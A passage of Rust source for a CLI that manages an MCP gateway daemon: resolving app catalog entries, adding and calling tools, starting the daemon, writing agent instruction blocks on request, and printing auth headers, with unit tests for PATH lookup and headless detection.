        if let Some(hit) = api::search_registry(&term)
            .unwrap_or_default()
            .into_iter()
            .find(|e| e.id == id)
        {
            return Ok(Some(hit));
        }
    }
    Ok(None)
}

fn resolve_add_entry(entry: Option<RegistryEntry>, opts: &mut AddOptions) -> Result<Option<RegistryEntry>, String> {
    let connection = opts.connection.clone();
    let resolved = entry
        .map(|e| resolve_registry_connection(&e, connection.as_deref()))
        .transpose()?;
    if resolved.is_some() {
        opts.connection = None;
    }
    Ok(resolved)
}

enum AppTarget {
    Mcp(Option<Box<RegistryEntry>>),
    Cli(String),
}

fn curated_mcp(target: &str, entries: Vec<RegistryEntry>) -> Result<Option<RegistryEntry>, String> {
    if let Some(entry) = entries.iter().find(|e| e.id.eq_ignore_ascii_case(target)) {
        return Ok(Some(entry.clone()));
    }
    let mut matches = entries.into_iter().filter(|e| e.name.eq_ignore_ascii_case(target));
    let first = matches.next();
    if matches.next().is_some() {
        return Err(format!("multiple MCP entries for {target}; use the exact catalog id"));
    }
    if first.is_some() {
        return Ok(first);
    }
    // Vendor-hosted OAuth fallback until the shared catalog lists Neon.
    // https://neon.com/docs/ai/neon-mcp-server
    if target.eq_ignore_ascii_case("neon") {
        return serde_json::from_value(json!({
            "id":"neon", "name":"Neon", "runtime":"remote", "url":"https://mcp.neon.tech/mcp",
            "transport":"http", "auth":"oauth"
        }))
        .map(Some)
        .map_err(|e| e.to_string());
    }
    Ok(None)
}

fn curated_cli(target: &str, catalog: &Value) -> Result<Option<String>, String> {
    let entries = catalog.as_array().ok_or("invalid CLI catalog")?;
    let key = target.to_ascii_lowercase();
    let mut hits = Vec::new();
    for item in entries {
        let Some(id) = item["id"].as_str() else { continue };
        if id.eq_ignore_ascii_case(target) {
            return Ok(Some(id.to_string()));
        }
        let name = item["name"].as_str().unwrap_or_default().to_ascii_lowercase();
        if name == key
            || name.strip_suffix(" cli") == Some(key.as_str())
            || item["command"].as_str().is_some_and(|s| s.eq_ignore_ascii_case(target))
        {
            hits.push(id.to_string());
        }
    }
    if hits.len() > 1 {
        return Err(format!("choose a CLI id: {}", hits.join(", ")));
    }
    Ok(hits.pop())
}

fn resolve_app(target: &str, connector: Option<&str>, run: bool, opts: &mut AddOptions) -> Result<AppTarget, String> {
    let cli = connector.is_some_and(|c| c.eq_ignore_ascii_case("cli"));
    if run && !cli {
        return Err("--run requires --connector cli".into());
    }
    let custom = opts.command.is_some() || opts.url.is_some() || opts.image.is_some();
    let server_flags = custom
        || opts.connection.is_some()
        || opts.runtime.is_some()
        || opts.id.is_some()
        || opts.name.is_some()
        || opts.cwd.is_some()
        || !opts.args.is_empty()
        || !opts.env.is_empty()
        || !opts.secrets.is_empty()
        || !opts.start;
    if cli && server_flags {
        return Err("server options cannot be used with --connector cli".into());
    }
    if custom {
        opts.id.get_or_insert_with(|| target.to_string());
        return Ok(AppTarget::Mcp(None));
    }
    let target = target.trim();
    if target.is_empty() {
        return Err("provide an app name or id".into());
    }
    if !cli && let Some(entry) = curated_mcp(target, api::registry()?)? {
        return resolve_add_entry(Some(entry), opts).map(|e| AppTarget::Mcp(e.map(Box::new)));
    }
    if cli || (connector.is_none() && !server_flags) {
        if let Some(id) = curated_cli(target, &api::cli_catalog()?)? {
            return Ok(AppTarget::Cli(id));
        }
        if cli {
            return Err(format!(
                "no curated CLI for {target}; try hypergate cli search {target}"
            ));
        }
    }
    let entry = public_entry(target)?
        .ok_or_else(|| format!("no MCP entry for {target}; try hypergate search {target} or --command <cmd>"))?;
    resolve_add_entry(Some(entry), opts).map(|e| AppTarget::Mcp(e.map(Box::new)))
}

pub fn add(target: &str, connector: Option<&str>, run: bool, opts: &AddOptions) -> Result<ExitCode, String> {
    let mut opts = opts.clone();
    let entry = match resolve_app(target, connector, run, &mut opts)? {
        AppTarget::Cli(id) => return cli_install_human(&id, run),
        AppTarget::Mcp(entry) => entry,
    };
    if let Some(e) = &entry {
        if e.runnable == Some(false) {
            return Err(format!(
                "`{}` is registry-listed but has no runnable local config{}",
                e.id,
                e.note.as_deref().map(|n| format!(" ({n})")).unwrap_or_default()
            ));
        }
        if let Some(note) = &e.note {
            println!("note: {note}");
        }
    }

    let config = build_add_config(entry.as_deref(), &opts, &|k| std::env::var(k).ok())?;
    let id = config.get("id").and_then(Value::as_str).unwrap_or(target).to_string();
    let reply = api::add_server(&config)?;

    // A remote OAuth server comes back with a sign-in URL instead of a state.
    if let Some(auth_url) = reply.get("authUrl").and_then(Value::as_str) {
        println!("{id} needs a browser sign-in. Opening:\n  {auth_url}");
        if open::that_detached(auth_url).is_err() {
            println!("(could not open a browser, so paste the URL above)");
        }
        println!("Run `hypergate list` once you're done to confirm it connected.");
        return Ok(ExitCode::SUCCESS);
    }

    match reply.get("state").and_then(Value::as_str) {
        Some("ready") => {
            let n = reply.get("tools").and_then(Value::as_array).map(Vec::len).unwrap_or(0);
            println!("Added {id}: ready, {n} tool(s) aggregated into the gateway.");
            Ok(ExitCode::SUCCESS)
        }
        Some("errored") => Err(format!(
            "added {id}, but it failed to start: {}. See `hypergate logs {id}`.",
            reply.get("error").and_then(Value::as_str).unwrap_or("unknown error")
        )),
        Some(state) => {
            println!("Added {id}: state {state}.");
            Ok(ExitCode::SUCCESS)
        }
        None => {
            println!("Added {id}.");
            Ok(ExitCode::SUCCESS)
        }
    }
}

pub fn remove(id: &str) -> Result<(), String> {
    api::remove_server(id)?;
    println!("Removed {id}");
    Ok(())
}

pub fn tools(server: Option<&str>) -> Result<(), String> {
    let result = api::mcp("tools/list", json!({}))?;
    let all = result
        .get("tools")
        .and_then(Value::as_array)
        .cloned()
        .unwrap_or_default();
    let prefix = server.map(|s| format!("{s}__"));
    let tools: Vec<&Value> = all
        .iter()
        .filter(|t| match &prefix {
            None => true,
            Some(p) => t.get("name").and_then(Value::as_str).is_some_and(|n| n.starts_with(p)),
        })
        .collect();
    if tools.is_empty() {
        match server {
            Some(s) => println!("No tools from `{s}` on the gateway. Is it running? (`hypergate list`)"),
            None => println!("The gateway exposes no tools yet. Add a server: hypergate catalog"),
        }
        return Ok(());
    }
    let name_w = tools
        .iter()
        .filter_map(|t| t.get("name").and_then(Value::as_str))
        .map(str::len)
        .max()
        .unwrap_or(4);
    for t in &tools {
        let name = t.get("name").and_then(Value::as_str).unwrap_or("?");
        let desc = t.get("description").and_then(Value::as_str).unwrap_or("");
        let first_line = desc.lines().next().unwrap_or("");
        println!("{name:<name_w$}  {}", clip(first_line, 90));
    }
    println!(
        "\n{} tool(s). Call one with: hypergate call <tool> '{{\"key\":\"value\"}}'",
        tools.len()
    );
    Ok(())
}

/// Returns false when the tool itself reported an error, so the CLI can exit
/// non-zero: a failed tool call must not look like a successful one in a script.
pub fn call(tool: &str, json_body: Option<&str>, pairs: &[String]) -> Result<bool, String> {
    let arguments = parse_tool_args(json_body, pairs)?;
    let result = api::mcp("tools/call", json!({ "name": tool, "arguments": arguments }))?;
    let text = render_tool_result(&result);
    let failed = result.get("isError").and_then(Value::as_bool).unwrap_or(false);
    if failed {
        crate::diagnostic!("{text}");
    } else {
        println!("{text}");
    }
    Ok(!failed)
}

// ── `hypergate start`: the one command that turns Hypergate on ───────────────

/// What `start` should do beyond bringing the daemon up.
pub struct StartOptions {
    /// Open the manager UI in a browser.
    pub open: bool,
    /// Create the launcher, if this is the first run.
    pub shortcut: bool,
    /// Also put an icon on the desktop, now rather than only on the first run.
    pub desktop: bool,
}

/// Is this a machine where opening a browser or making a desktop icon is wrong?
///
/// Pure, with the environment injected, so every case is testable: setting real
/// env vars in a test would race the other tests in the same process.
///
/// `HYPERGATE_HEADLESS` decides outright when it is set, because no heuristic
/// covers every container, remote desktop and CI runner, and a user who is told
/// "we guessed wrong" needs something to say back.
pub fn is_headless(platform: &str, var: impl Fn(&str) -> Option<String>) -> bool {
    match var("HYPERGATE_HEADLESS").as_deref() {
        Some("1") => return true,
        Some("0") => return false,
        _ => {}
    }
    let set = |k: &str| var(k).is_some_and(|v| !v.is_empty());
    // An SSH session or a CI runner has a user, but not one who can see a window.
    if set("CI") || set("SSH_CONNECTION") || set("SSH_TTY") {
        return true;
    }
    // Windows and macOS always have a session to draw on; Linux may not.
    platform == "linux" && !set("DISPLAY") && !set("WAYLAND_DISPLAY")
}

/// `hypergate start`: bring the daemon up, and on a desktop make it usable in
/// the same breath — a launcher to click next time, and the manager on screen.
///
/// This is the whole install story after `npm install -g hypergated`, which is
/// why it does three things instead of one: a user who has just installed a
/// manager wants to see it, not to be told the next two commands to type. The
/// pieces stay available separately (`shortcut install`, `open`) and every one
/// of them can be turned off here, so the scripted and headless uses that only
/// want a daemon still get exactly that.
pub fn start(opts: &StartOptions) -> Result<(), String> {
    use std::time::Duration;

    use crate::{daemon, paths, secrets, shortcut};

    let headless = is_headless(std::env::consts::OS, |k| std::env::var(k).ok());

    // 1. The daemon. Keychain first, so it inherits HYPERGATE_TOKEN and never
    //    writes the token to disk in the clear.
    if api::is_up() {
        println!("Daemon    already running at {}", paths::base_url());
    } else {
        let _ = secrets::adopt_gateway_token();
        let pid = daemon::spawn_detached()?;
        if !daemon::wait_until_up(Duration::from_secs(20)) {
            return Err(format!("daemon (pid {pid}) did not answer /health within 20s"));
        }
        println!("Daemon    started (pid {pid}) at {}", paths::base_url());
    }

    // 2. The launcher. Once, unless asked again: someone who deleted the icon
    //    on purpose should not find it back after the next start.
    if opts.shortcut && !headless {
        let made = if opts.desktop {
            shortcut::install(true)
        } else {
            shortcut::install_once(false)
        };
        match made {
            Ok(paths) if paths.is_empty() => {}
            Ok(paths) => {
                for path in &paths {
                    println!("Launcher  {}", path.display());
                }
                if let Some(note) = shortcut::path_notice() {
                    println!("PATH      {note}");
                }
            }
            // Never fatal: the daemon is up, which is what was asked for.
            Err(e) => println!("Launcher  could not be created ({e})"),
        }
    }

    // 3. The manager.
    let url = api::ui_url();
    if opts.open && !headless {
        match open::that_detached(&url) {
            Ok(()) => println!("Manager   opened at {url}"),
            Err(e) => println!("Manager   {url}  (couldn't open a browser: {e})"),
        }
    } else {
        println!("Manager   {url}");
    }

    // 4. Whatever the daemon already knew about updates. Cached by definition:
    //    `/api/update` never fetches, so this cannot slow a start down or make
    //    one fail on a machine with no network.
    if let Ok(info) = api::update()
        && info.update_available
        && let Some(latest) = info.latest.as_deref()
    {
        println!("Update    v{latest} available — run `hypergate update --apply`");
    }

    // 5. A suggestion, never a write: agents that have not been told about
    //    Hypergate in their global instructions. Same cached-and-local rule as
    //    the update line, so a start never waits on it.
    if let Ok(status) = api::instructions_status()
        && let Some(line) = instructions_hint(&status)
    {
        println!("{line}");
    }
    Ok(())
}

// ── agent instruction files ─────────────────────────────────────────────────
//
// A Hypergate block in each harness's global instruction file. The daemon does
// the writing (core's agent-instructions.ts holds the rules); this is the
// terminal surface for it. The CLI forwards its own `CLAUDE_CONFIG_DIR` and
// `CODEX_HOME`, because a daemon the OS started never sees a shell's exports.

/// The config-home overrides this shell knows about, for the daemon to honour.
pub fn instruction_homes() -> serde_json::Map<String, Value> {
    let mut homes = serde_json::Map::new();
    for key in ["CLAUDE_CONFIG_DIR", "CODEX_HOME"] {
        if let Ok(v) = std::env::var(key)
            && !v.trim().is_empty()
        {
            homes.insert(key.into(), Value::String(v));
        }
    }
    homes
}

/// The `hypergate start` line, when some detected harness has no block anywhere.
pub fn instructions_hint(status: &Value) -> Option<String> {
    let rows = status["harnesses"].as_array()?;
    let installed = rows.iter().any(|h| h["installed"].as_bool().unwrap_or(false));
    let detected: Vec<&str> = rows
        .iter()
        .filter(|h| h["detected"].as_bool().unwrap_or(false))
        .filter_map(|h| h["name"].as_str())
        .collect();
    if installed || detected.is_empty() {
        return None;
    }
    Some(format!(
        "Agents    {} not told about Hypergate yet: `hypergate instructions install --all`",
        detected.join(", ")
    ))
}

pub fn instructions_status_human() -> Result<ExitCode, String> {
    let status = api::instructions_status()?;
    let rows = status["harnesses"]
        .as_array()
        .ok_or("unexpected instructions response")?;
    println!("{:<14}  {:<14}  FILE", "HARNESS", "STATE");
    for h in rows {
        let state = if h["damaged"].as_bool().unwrap_or(false) {
            "needs hand fix"
        } else if h["current"].as_bool().unwrap_or(false) {
            "installed"
        } else if h["installed"].as_bool().unwrap_or(false) {
            "out of date"
        } else if h["detected"].as_bool().unwrap_or(false) {
            "not installed"
        } else {
            "not detected"
        };
        println!(
            "{:<14}  {:<14}  {}",
            h["id"].as_str().unwrap_or("?"),
            state,
            h["path"].as_str().unwrap_or("")
        );
        if let Some(note) = h["note"].as_str() {
            println!("{:<14}  {:<14}  note: {note}", "", "");
        }
    }
    if let Some(skipped) = status["skipped"].as_array() {
        for s in skipped {
            println!(
                "skipped: {} ({})",
                s["name"].as_str().unwrap_or("?"),
                s["reason"].as_str().unwrap_or("")
            );
        }
    }
    Ok(ExitCode::SUCCESS)
}

/// `install` / `remove` for one harness id, or `all`.
pub fn instructions_write_json(target: &str, remove: bool) -> Result<Value, String> {
    let body = json!({ "homes": Value::Object(instruction_homes()) });
    if remove {
        api::remove_instructions(target, &body)
    } else {
        api::install_instructions(target, &body)
    }
}

pub fn instructions_write_human(harness: Option<&str>, all: bool, remove: bool) -> Result<ExitCode, String> {
    let target = instructions_target(harness, all)?;
    let out = instructions_write_json(&target, remove)?;
    let results = out["results"].as_array().cloned().unwrap_or_default();
    if results.is_empty() {
        println!(
            "{}",
            if remove {
                "No Hypergate instructions to remove."
            } else {
                "No agent harnesses detected on this machine."
            }
        );
    }
    let mut failed = false;
    for r in &results {
        let path = r["path"].as_str().unwrap_or("");
        let id = r["id"].as_str().unwrap_or("?");
        if let Some(err) = r["error"].as_str() {
            failed = true;
            println!("{id:<14}  failed     {path}: {err}");
        } else if r["changed"].as_bool().unwrap_or(false) {
            println!("{id:<14}  {}  {path}", if remove { "removed  " } else { "written  " });
            if let Some(b) = r["backup"].as_str() {
                println!("{:<14}  backup     {b}", "");
            }
        } else {
            println!("{id:<14}  unchanged  {path}");
        }
    }
    Ok(if failed { ExitCode::from(1) } else { ExitCode::SUCCESS })
}

/// One harness id or `--all`, never both and never neither.
pub fn instructions_target(harness: Option<&str>, all: bool) -> Result<String, String> {
    match (harness, all) {
        (Some(_), true) => Err("pass a harness id or --all, not both".into()),
        (Some(h), false) => Ok(h.to_string()),
        (None, true) => Ok("all".into()),
        (None, false) => Err("pass a harness id (see `hypergate instructions status`) or --all".into()),
    }
}

// ── mcp-headers: the credential a client fetches instead of storing ─────────
//
// A harness that supports a headers helper (Claude Code's `headersHelper`) runs
// a command at every connection and sends whatever JSON it prints. That turns
// the gateway token from something copied into a config file once — and stale
// the moment it rotates — into something resolved fresh each time, so a token
// change, a re-created agent, or a moved port costs a reconnect rather than a
// silent "failed to connect" the user has to go diagnose.
//
// This is the command they run. Its whole contract is: one JSON object of
// headers on stdout, nothing else, ever.

/// The JSON object a headers helper writes to stdout.
///
/// Built with `serde_json` rather than `format!` so a token that somehow
/// contained a quote produces valid JSON instead of a parse error at the far end.
pub fn headers_json(token: &str) -> String {
    json!({ "Authorization": format!("Bearer {token}") }).to_string()
}

/// Resolve `key` to an agent and print its headers.
///
/// Errors go to stderr and a non-zero exit, never to stdout: the caller parses
/// stdout as JSON, so an explanation printed there would be read as a header.
pub fn mcp_headers(key: &str, create: bool) -> Result<String, String> {
    if !api::is_up() {
        return Err(format!(
            "no daemon is answering at {} — start one with `hypergate start`",
            api::ui_url()
        ));
    }
    let agent = api::resolve_client(key, create).map_err(|e| explain_resolve(key, &e))?;
    // Minting a credential is not something to do silently. stderr, because
    // stdout belongs to the client parsing this.
    if agent.created {
        crate::diagnostic!(
            "hypergate: created connected agent \"{}\" ({}), with access to every server",
            agent.name,
            agent.id
        );
    }
    Ok(headers_json(&agent.token))
}

/// Turn the daemon's machine-readable refusal into the sentence that says what
/// to do about it. The status codes come from `/api/clients/resolve`.
fn explain_resolve(key: &str, err: &str) -> String {
    if err.contains("not_found") {
        format!("no connected agent matches \"{key}\" — connect one in the manager, or pass --create to make it now")
    } else if err.contains("ambiguous") {
        format!("\"{key}\" matches more than one connected agent — name the one you mean by its id")
    } else {
        err.to_string()
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn app_name_routes() {
        let neon = super::curated_mcp("NeOn", vec![]).unwrap().unwrap();
        let cfg = super::build_add_config(Some(&neon), &Default::default(), &|_| None).unwrap();
        assert_eq!(cfg["url"], "https://mcp.neon.tech/mcp");
        assert_eq!(cfg["auth"], "oauth");
        let mut other = neon.clone();
        other.id = "other".into();
        other.name = "Neon DB".into();
        assert_eq!(
            super::curated_mcp("neon db", vec![other.clone()]).unwrap().unwrap().id,
            "other"
        );
        assert!(super::curated_mcp("neon db", vec![other.clone(), other]).is_err());
        assert!(super::curated_mcp("neo", vec![neon]).unwrap().is_none());
        let clis = serde_json::json!([{"name":"GitHub CLI", "id":"gh"}]);
        assert_eq!(super::curated_cli("GitHub", &clis).unwrap().as_deref(), Some("gh"));
        assert_eq!(super::curated_cli("git", &clis).unwrap(), None);
        let mut opts = super::AddOptions {
            command: Some("custom".into()),
            start: true,
            ..Default::default()
        };
        assert!(super::resolve_app("neon", Some("cli"), false, &mut opts).is_err());
        assert!(super::resolve_app("neon", None, true, &mut opts).is_err());
        assert!(matches!(
            super::resolve_app("neon", None, false, &mut opts),
            Ok(super::AppTarget::Mcp(None))
        ));
        assert_eq!(opts.id.as_deref(), Some("neon"));
    }

    #[test]
    fn refusal_lines_and_exit_codes_are_the_contract() {
        assert_eq!(
            super::needs_line(true, "gmail", "Gmail"),
            "hypergate: needs-setup id=gmail name=\"Gmail\""
        );
        assert_eq!(
            super::needs_line(false, "fly", "Fly \"prod\"\n"),
            "hypergate: needs-access id=fly name=\"Fly 'prod' \""
        );
        assert_eq!(super::refusal_status(true), 78);
        assert_eq!(super::refusal_status(false), 77);
    }

    use super::*;

    // ── credential lockdown ──

    fn scratch(tag: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("hypergate-run-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// An empty file that PATH search will accept: executable on unix.
    fn exe(p: std::path::PathBuf) {
        std::fs::write(&p, b"").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
    }

    #[cfg(unix)]
    #[test]
    fn resolve_program_skips_a_non_executable_namesake() {
        let root = scratch("noexec");
        let first = root.join("first");
        let second = root.join("second");
        std::fs::create_dir_all(&first).unwrap();
        std::fs::create_dir_all(&second).unwrap();
        // A text file named `git` earlier on PATH, the real one later.
        std::fs::write(first.join("git"), b"not a program").unwrap();
        exe(second.join("git"));
        let path = std::env::join_paths([&first, &second]).unwrap();
        let got = resolve_program("git", Some(&path), &root, &[String::new()]).unwrap();
        assert_eq!(got, second.join("git"));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn instructions_status_forwards_the_same_homes_as_writes() {
        let mut homes = serde_json::Map::new();
        assert_eq!(api::instructions_status_path(&homes), "/api/instructions");
        homes.insert("CLAUDE_CONFIG_DIR".into(), json!("/home/me/alt claude"));
        homes.insert("CODEX_HOME".into(), json!("/home/me/.codex-work"));
        assert_eq!(
            api::instructions_status_path(&homes),
            "/api/instructions?CLAUDE_CONFIG_DIR=%2Fhome%2Fme%2Falt%20claude&CODEX_HOME=%2Fhome%2Fme%2F.codex-work"
        );
    }

    #[test]
    fn resolve_program_walks_path_in_order() {
        let root = scratch("order");
        let first = root.join("first");
        let second = root.join("second");
        std::fs::create_dir_all(&first).unwrap();
        std::fs::create_dir_all(&second).unwrap();
        exe(second.join("tool"));
        exe(first.join("tool"));
        let path = std::env::join_paths([&first, &second]).unwrap();
        let got = resolve_program("tool", Some(&path), &root, &[String::new()]).unwrap();
        assert_eq!(got, first.join("tool"));
        assert!(got.is_absolute());
        assert!(resolve_program("missing", Some(&path), &root, &[String::new()]).is_none());
        assert!(resolve_program("tool", None, &root, &[String::new()]).is_none());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn resolve_program_takes_a_path_as_a_path() {
        let root = scratch("path");
        std::fs::write(root.join("local-tool"), b"").unwrap();
        // Relative to cwd, made absolute; PATH is never consulted.
        let got = resolve_program("./local-tool", None, &root, &[String::new()]).unwrap();
        assert!(got.is_absolute());
        assert!(got.ends_with("local-tool"));
        let abs = root.join("local-tool");
        assert_eq!(
            resolve_program(abs.to_str().unwrap(), None, &root, &[String::new()]).unwrap(),
            abs
        );
        assert!(resolve_program("./nope", None, &root, &[String::new()]).is_none());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn strip_quotes_drops_a_matched_pair() {
        assert_eq!(
            strip_quotes("\"C:\\Program Files\\gh.exe\""),
            "C:\\Program Files\\gh.exe"
        );
        assert_eq!(strip_quotes("gh"), "gh");
        assert_eq!(strip_quotes("\"gh"), "\"gh", "a lone quote is not a pair");
        assert_eq!(strip_quotes("gh\""), "gh\"");
        assert_eq!(strip_quotes(""), "");
    }

    #[test]
    fn resolve_program_takes_a_quoted_path_as_a_path() {
        let root = scratch("quoted-path");
        let spaced = root.join("with space");
        std::fs::create_dir_all(&spaced).unwrap();
        exe(spaced.join("my tool"));
        let real = spaced.join("my tool");
        // What a caller whose shell left the quotes in the string passes.
        let quoted = format!("\"{}\"", real.to_string_lossy());
        assert_eq!(
            resolve_program(strip_quotes(&quoted), None, &root, &[String::new()]).unwrap(),
            real
        );
        // Without the strip it is one file that does not exist.
        assert!(resolve_program(&quoted, None, &root, &[String::new()]).is_none());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn resolve_program_tries_extensions_in_order() {
        let root = scratch("ext");
        // Fixture names match the extensions exactly, so the test holds on a
        // case-sensitive filesystem too (Linux CI); on Windows PATHEXT is
        // upper case and the filesystem answers either spelling.
        exe(root.join("gh.CMD"));
        exe(root.join("gh.EXE"));
        let path = std::env::join_paths([&root]).unwrap();
        let exts = vec![".EXE".to_string(), ".CMD".to_string(), String::new()];
        let got = resolve_program("gh", Some(&path), &root, &exts).unwrap();
        assert!(got.to_string_lossy().to_lowercase().ends_with("gh.exe"), "{got:?}");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn resolve_body_carries_program_and_args_only_when_known() {
        let body = api::resolve_body(
            Some("claude-code"),
            &["github".into()],
            Some("/usr/bin/gh"),
            &["repo".into(), "list".into()],
            &api::RunContext::default(),
        );
        assert_eq!(
            body,
            json!({ "agent": "claude-code", "ids": ["github"], "program": "/usr/bin/gh", "args": ["repo", "list"] })
        );
        assert_eq!(
            api::resolve_body(None, &[], None, &["x".into()], &api::RunContext::default()),
            json!({})
        );
    }

    #[test]
    fn resolve_body_carries_the_folder_for_profile_rules() {
        let ctx = api::RunContext {
            profile: Some("nekko-labs"),
            cwd: Some("/code/app"),
            remote: Some("git@github.com:nekko-labs/app.git"),
        };
        assert_eq!(
            api::resolve_body(None, &[], None, &[], &ctx),
            json!({ "profile": "nekko-labs", "cwd": "/code/app", "remote": "git@github.com:nekko-labs/app.git" })
        );
    }

    #[test]
    fn update_messages_name_the_credential_and_never_the_value() {
        let row = json!({ "id": "gh-work", "name": "GitHub token", "hint": "ghp_…ab12" });
        assert_eq!(
            value_prompt(Some(&row), "gh-work"),
            "New value for GitHub token (gh-work, now ghp_…ab12), input hidden: "
        );
        assert_eq!(value_prompt(None, "stripe"), "Value for stripe, input hidden: ");
        assert_eq!(
            updated_line("GitHub token", "gh-work", "ghp_…cd34", 1),
            "Updated GitHub token (gh-work): now ghp_…cd34. 1 server(s) restarted onto the new value."
        );
        let err = unknown_update_target("gh-wrok");
        assert!(err.contains("cred ls") && err.contains("cred set gh-wrok"), "{err}");
    }

    #[test]
    fn rule_patterns_make_relative_paths_absolute() {
        let abs = rule_pattern(".");
        assert!(std::path::Path::new(&abs).is_absolute(), "{abs}");
        assert_eq!(rule_pattern("github.com/nekko-labs/"), "github.com/nekko-labs");
        assert_eq!(rule_pattern("~/code/acme"), "~/code/acme");
    }

    #[test]
    fn programs_change_reads_the_flags() {
        assert_eq!(programs_change(&[], false, false), None);
        assert_eq!(programs_change(&[], true, false), Some(None));
        assert_eq!(programs_change(&[], false, true), Some(Some(vec![])));
        assert_eq!(
            programs_change(&["gh".into(), "git".into()], false, false),
            Some(Some(vec!["gh".to_string(), "git".to_string()]))
        );
        assert_eq!(api::programs_body(None), json!({ "programs": null }));
        assert_eq!(
            api::programs_body(Some(&["gh".to_string()])),
            json!({ "programs": ["gh"] })
        );
    }

    #[test]
    fn describe_programs_says_whether_it_is_the_default() {
        assert_eq!(
            describe_programs(&json!({ "programs": ["gh", "git"], "defaultPrograms": ["gh"] })),
            "gh, git"
        );
        assert_eq!(
            describe_programs(&json!({ "programs": [], "defaultPrograms": ["gh"] })),
            "no programs"
        );
        assert_eq!(
            describe_programs(&json!({ "defaultPrograms": ["flyctl", "fly"] })),
            "flyctl, fly (default)"
        );
        assert!(describe_programs(&json!({ "defaultPrograms": [] })).starts_with("no programs (no default"));
    }

    #[test]
    fn describe_lockdown_is_plain_about_a_missing_prompt() {
        let on_with_touch_id = json!({ "enabled": true, "presence": { "available": true, "method": "touch-id" } });
        let text = describe_lockdown(&on_with_touch_id);
        assert!(text.contains("Credential lockdown: on"));
        assert!(text.contains("touch-id"));
        let on_without =
            json!({ "enabled": true, "presence": { "available": false, "method": "none", "detail": "no polkit" } });
        let text = describe_lockdown(&on_without);
        assert!(text.contains("unavailable on this machine (no polkit)"));
        assert!(text.contains("fall back to the master token alone"));
        let off =
            json!({ "enabled": false, "presence": { "available": false, "method": "none" }, "consent": "unavailable" });
        let text = describe_lockdown(&off);
        assert!(text.contains("Credential lockdown: off"));
        assert!(!text.contains("fall back"));
        assert!(text.contains("cannot ask"));
    }

    #[test]
    fn instructions_hint_only_when_detected_and_nothing_installed() {
        let none = json!({ "harnesses": [
            { "name": "Claude Code", "detected": true, "installed": false },
            { "name": "Codex", "detected": true, "installed": false },
            { "name": "OpenCode", "detected": false, "installed": false },
        ]});
        let line = instructions_hint(&none).expect("a hint");
        assert!(line.contains("Claude Code, Codex"));
        assert!(line.contains("hypergate instructions install --all"));
        assert!(!line.contains("OpenCode"));

        let some = json!({ "harnesses": [
            { "name": "Claude Code", "detected": true, "installed": true },
            { "name": "Codex", "detected": true, "installed": false },
        ]});
        assert_eq!(instructions_hint(&some), None);
        assert_eq!(instructions_hint(&json!({ "harnesses": [] })), None);
        assert_eq!(instructions_hint(&json!({})), None);
    }

    #[test]
    fn instructions_target_needs_exactly_one_of_id_or_all() {
        assert_eq!(instructions_target(Some("codex"), false).unwrap(), "codex");
        assert_eq!(instructions_target(None, true).unwrap(), "all");
        assert!(instructions_target(Some("codex"), true).is_err());
        assert!(instructions_target(None, false).is_err());
    }

    fn entry() -> RegistryEntry {
        serde_json::from_value(json!({
            "id": "nekko-agent",
            "name": "Nekko Agent",
            "description": "Drive the local agent",
            "runtime": "process",
            "command": "nekko-agent",
            "args": ["mcp"],
            "official": true,
            "recommended": true,
        }))
        .unwrap()
    }

    fn opts() -> AddOptions {
        AddOptions {
            start: true,
            ..Default::default()
        }
    }

    fn no_env(_: &str) -> Option<String> {
        None
    }

    /// An environment built from pairs, for the headless heuristic.
    fn env<'a>(pairs: &'a [(&'a str, &'a str)]) -> impl Fn(&str) -> Option<String> + 'a {
        move |k: &str| pairs.iter().find(|(key, _)| *key == k).map(|(_, v)| (*v).to_string())
    }

    #[test]
    fn a_desktop_is_not_headless_but_ci_and_ssh_are() {
        for os in ["windows", "macos"] {
            assert!(!is_headless(os, no_env), "{os} always has a session to draw on");
        }
        assert!(is_headless("linux", no_env), "no DISPLAY, no window");
        assert!(!is_headless("linux", env(&[("DISPLAY", ":0")])));
        assert!(!is_headless("linux", env(&[("WAYLAND_DISPLAY", "wayland-0")])));

        for remote in ["CI", "SSH_CONNECTION", "SSH_TTY"] {
            assert!(is_headless("windows", env(&[(remote, "1")])), "{remote}");
            // Even with a display: an X server on the far end of an SSH session
            // is not somewhere to pop a browser tab.
            assert!(
                is_headless("linux", env(&[(remote, "1"), ("DISPLAY", ":0")])),
                "{remote}"
            );
        }
        // An empty value is how CI vars often arrive when they mean "not set".
        assert!(!is_headless("macos", env(&[("CI", "")])));
    }

    #[test]
    fn the_headless_override_wins_in_both_directions() {
        assert!(is_headless("macos", env(&[("HYPERGATE_HEADLESS", "1")])));
        assert!(!is_headless("linux", env(&[("HYPERGATE_HEADLESS", "0"), ("CI", "1")])));
        // Anything else is not an answer, so the heuristic still decides.
        assert!(is_headless("linux", env(&[("HYPERGATE_HEADLESS", "yes")])));
    }

    #[test]
    fn parses_key_value_pairs_including_values_with_equals() {
        assert_eq!(parse_kv("A=1").unwrap(), ("A".into(), "1".into()));
        assert_eq!(parse_kv("URL=a=b").unwrap(), ("URL".into(), "a=b".into()));
        assert_eq!(parse_kv("EMPTY=").unwrap(), ("EMPTY".into(), String::new()));
        assert!(parse_kv("NOPE").is_err());
        assert!(parse_kv("=1").is_err());
    }

    #[test]
    fn builds_a_catalog_entry_verbatim() {
        let cfg = build_add_config(Some(&entry()), &opts(), &no_env).unwrap();
        assert_eq!(cfg["id"], json!("nekko-agent"));
        assert_eq!(cfg["name"], json!("Nekko Agent"));
        assert_eq!(cfg["command"], json!("nekko-agent"));
        assert_eq!(cfg["args"], json!(["mcp"]));
        assert_eq!(cfg["runtime"], json!("process"));
        assert_eq!(cfg["enabled"], json!(true));
    }

    #[test]
    fn overrides_beat_the_catalog_entry() {
        let o = AddOptions {
            id: Some("nekko-agent-dev".into()),
            name: Some("Nekko Agent (dev)".into()),
            command: Some("node".into()),
